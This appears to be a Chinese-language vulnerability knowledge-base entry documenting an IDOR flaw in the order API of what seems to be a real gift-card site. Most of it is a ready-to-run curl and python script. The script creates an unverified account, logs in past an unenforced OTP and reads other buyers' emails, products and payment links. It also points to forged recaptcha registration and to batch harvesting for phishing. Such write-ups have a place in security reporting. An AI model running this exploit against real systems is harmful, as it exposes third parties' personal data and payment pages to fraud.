# GET /api/orders/{order_id} 按凭据分档投影：匿名读基础对象；任意登录用户读到他人订单完整投影（IDOR，归属校验缺失）

## 一句话
同一 URL、同一 `order_id`，响应投影由「**是否持有有效 NextAuth 会话**」这一个条件决定：

| 身份 | 状态码 | 体积（实测） | 多出的敏感字段 |
|---|---|---|---|
| 匿名（无 Cookie / Authorization） | 200 | 约 767–797B | 无（仅基础订单对象） |
| 任意普通账号会话（role=user、emailVerified=false、与订单无任何归属关系） | 200 | 约 1170–1200B | `client_email`（买家邮箱）、`products[]`（商品/面额）、`payment_link`（可打开的第三方支付页） |

同账号再打 `/api/users/order-details?order_id=<同一单>` → **404 `{"error":"Order not found"}`**。
说明归属校验在别的端点确实存在，本端点是把「已登录」误当成「有权限」——实现遗漏，不是站点有意开放。

## 前置条件
1. **一个零成本普通账号**（二选一，均无需收信）：
   - App 通道：`POST /api/mobile/auth {"method":"register","name":...,"email":...,"password":...}` → 直接签发 60 天 JWT，无邮箱验证；
   - Web 通道：`POST /api/register` 带任意 `03AGdBq2...` 开头 48 位伪造 recaptchaToken（见 kb#835）。
2. **换 NextAuth 会话**：`GET /api/auth/csrf` → `POST /api/auth/callback/credentials`；OTP 第二因子服务端从未强制，口令正确即可（见 kb#996）。拿到 `__Secure-next-auth.session-token`。
3. **一个 8 位十六进制 order_id**。来源：前端公开 chunk、`/en/redeem/{id}` 页面、订单列表页 HTML。真实已交付单可直接用于验证。
4. **全程直连源站**：`curl --noproxy '*'`，或 python `requests(trust_env=False)`。走会改写响应的代理/边缘层会造成假阴性。

## 复现（curl）

```bash
B=https://<TARGET_HOST>
UA='Mozilla/5.0'
JAR=/tmp/jar.txt; rm -f "$JAR"
ORDER=<8位hex>          # 任意他人订单；先用一个真实单号校准
MAIL="probe$(date +%s)@example.com"
PASS='Str0ng!Passw0rd#2026'

# ---------- 0) 匿名基线：只拿到脱敏投影 ----------
curl -sS --noproxy '*' -D anon.hdr -o anon.json \
     "$B/api/orders/$ORDER" -H "User-Agent: $UA"
wc -c anon.json
python3 - <<'PY'
import json;d=json.load(open('anon.json'))
print('len(keys)=',len(d))
print('has email/products/payment_link =',
      any(k in d for k in ('client_email','products','payment_link')))
PY
# 期望：约 767–797B，三字段全部缺失

# ---------- 1) 零成本造号（App 通道，无邮箱验证） ----------
curl -sS --noproxy '*' -X POST "$B/api/mobile/auth" \
     -H 'Content-Type: application/json' \
     -d "{\"method\":\"register\",\"name\":\"Probe User\",\"email\":\"$MAIL\",\"password\":\"$PASS\"}"
# 期望 200 {"token":"eyJ...","user":{"email":"$MAIL","emailVerified":false}}

# ---------- 2) 换 NextAuth 会话（credentials，OTP 未强制） ----------
CSRF=$(curl -sS --noproxy '*' -c "$JAR" "$B/api/auth/csrf" \
       | python3 -c 'import sys,json;print(json.load(sys.stdin)["csrfToken"])')
curl -sS --noproxy '*' -b "$JAR" -c "$JAR" -X POST "$B/api/auth/callback/credentials" \
     -H 'Content-Type: application/x-www-form-urlencoded' \
     --data-urlencode "csrfToken=$CSRF" \
     --data-urlencode "email=$MAIL" \
     --data-urlencode "password=$PASS" \
     --data-urlencode "callbackUrl=$B/en" \
     --data-urlencode 'json=true'
curl -sS --noproxy '*' -b "$JAR" "$B/api/auth/session"
# 期望 {"user":{"email":"$MAIL","role":"user","emailVerified":false,...}}

# ---------- 3) 核心阳性：同一 order_id，带会话再读 ----------
curl -sS --noproxy '*' -b "$JAR" -D sess.hdr -o sess.json \
     "$B/api/orders/$ORDER" -H "User-Agent: $UA"
wc -c sess.json
python3 - <<'PY'
import json;d=json.load(open('sess.json'))
print('client_email =', d.get('client_email'))
print('products     =', d.get('products'))
print('payment_link =', d.get('payment_link'))
PY
# 期望：约 1170–1200B，三个字段齐出，且 client_email 不是本账号

# ---------- 4) 对照：真正有归属校验的端点 ----------
curl -sS --noproxy '*' -b "$JAR" -o /dev/null \
     -w 'order-details=%{http_code} %{size_download}B\n' \
     "$B/api/users/order-details?order_id=$ORDER"
# 期望 404 {"error":"Order not found"}
# 同一账号、同一订单，两条端点结论相反 => /api/orders/{id} 漏挂归属校验

# ---------- 5) 阴性对照（都要做，防止把缓存/头伪造当结论） ----------
# 5a 伪造会话 cookie
curl -sS --noproxy '*' -o /dev/null -w 'forged=%{size_download}B\n' \
     -H 'Cookie: __Secure-next-auth.session-token=AAAAAAAA' "$B/api/orders/$ORDER"
# 期望仍为匿名档体积（约 767–797B），无权限提升
# 5b 伪造身份头
for H in 'X-User-Email: x@example.com' 'X-User-Id: 1' \
         'X-Requested-With: XMLHttpRequest' 'Referer: '"$B"'/' 'Origin: '"$B"; do
  curl -sS --noproxy '*' -o /dev/null -w "$H -> %{size_download}B\n" \
       -H "$H" "$B/api/orders/$ORDER"
done   # 期望全部仍是匿名档
# 5c 六个投影参数都不改变响应（投影只由登录态决定）
for q in 'full=1' 'include=cards' 'withCards=true' 'expand=cards' 'detail=full' 'admin=1'; do
  curl -sS --noproxy '*' -o /dev/null -w "$q -> %{size_download}B\n" \
       "$B/api/orders/$ORDER?$q"
done   # 期望恒为当前身份的档位体积
```

**登录态下的完整投影形状（脱敏样例）**

```json
{"_id":"<objectid>","order_id":"<8hex>","order_description":"1x of <Brand> 500 USD",
 "client_email":"<buyer@example.com>",
 "products":[{"productId":"<24hex>","productValue":"<Brand> 500 USD","productQuantity":1,
              "brandId":"<24hex>","brandName":"<Brand>","brandImage":"https://<s3>/<brand>.png"}],
 "payment_link":"https://paypage.ngenius-payments.com/?code=<REDACTED>",
 "payment_status":"delivered","payment_amount_usd":510,"payment_gateway":"android app",
 "requestId":"<order_id>-1000-1000-A000-000000000000","createdAt":"2024-08-13T15:56:38.198Z"}
```

## 判据（必须同时成立）
1. **分档**：匿名 200 且 `client_email/products/payment_link` 三字段缺失；同一单带普通会话 200 且三字段齐出。只测匿名会漏判。
2. **归属**：该单属于第三方（或另一自有账号），本账号从未建过此单；`/api/users/order-details?order_id=<同单>` 对该账号返回 404 → 归属校验存在但本端点未挂。
3. **抗干扰**：多轮交替复测，匿名档与登录档各自 md5 稳定不变（非缓存抖动）；伪造 session token、X-User-Email / X-User-Id / X-Requested-With / Referer / Origin 均不能提升到登录档。
4. **主键面**：该端点同时接受 8 位 hex `order_id` 与 24 位 Mongo ObjectId；两者在匿名/登录两档下行为一致。ObjectId 段（固定前缀 + 连续下推）不可枚举，实际枚举面是 8 位 hex。
5. **只读**：`GET /api/orders` 根路由 401、`DELETE /api/orders/{id}` 403（Admin access required）、`PUT/PATCH/POST` 405 → 单段子路由漏挂鉴权，影响限定为读。

## 常见失败原因
- **只测匿名档就收工**：匿名返回 200 但无 email/products/payment_link，容易误判为「已脱敏 / 已修复」。本条的全部增量在**登录态**，必须补第 3 步。
- **Cookie 没带对**：`__Secure-` 前缀 cookie 必须走 https + cookie jar（`-c/-b` 配对）；手工拼 Header 容易漏。
- **NextAuth 登录失败**：`csrfToken` 必须现取；`callbackUrl` 要与站点同源；`json=true` 便于判读；OTP 字段可省略（见 kb#996）。
- **拿 ObjectId 枚举**：固定前缀连续下推 46 个全 404，别在这上面耗预算；用 8 位 hex。
- **试图用投影参数加字段**：`full/include/withCards/expand/detail/admin` 六组全部无效，投影只由「是否登录」决定。
- **想在该端点拿卡码**：`cards` / `cardCodes` / `pin` / `serial` 始终不存在。本端点是 PII + 支付链接泄露，不是发卡口，不要定成 critical。
- **已修复**：登录态读他人单返回 404/403，或匿名档也开始返回 `client_email`（说明统一了投影但归属仍未校验，需再验一次）。

## 影响
一个零成本、零邮箱验证的账号即可对任意已知 order_id 取得：买家邮箱（PII）、购买商品与面额、订单金额、订单状态，以及**可直接打开的第三方支付页链接**。
- 可批量读取（配合 App 注册无验证/无限造号，见 kb#959），形成买家邮箱与消费能力清单；
- 可用于社工、钓鱼、骚扰与定向欺诈（知道对方买了什么、花了多少、支付页在哪）；
- 与「请求体 email 决定订单归属」（kb#959）叠加，可先以自己的 email 建单再读回完整投影，做「合法外观」；
- 未取得 cardCode/pin/serial，故定 **high** 而非 critical。

## 关联条目
- kb#848：同端点的匿名零凭据面（本条为其增量合并，保留匿名侧 8 位 hex 存在性 oracle 与写方法阴性对照）
- kb#959：请求体 email 字面量作为订单归属键 + App 注册无限造号
- kb#996：NextAuth credentials 的 OTP 第二因子从未强制
- kb#947：POST /api/orders/nowpayments 零鉴权建单
- kb#835：POST /api/register 伪造 recaptchaToken 注册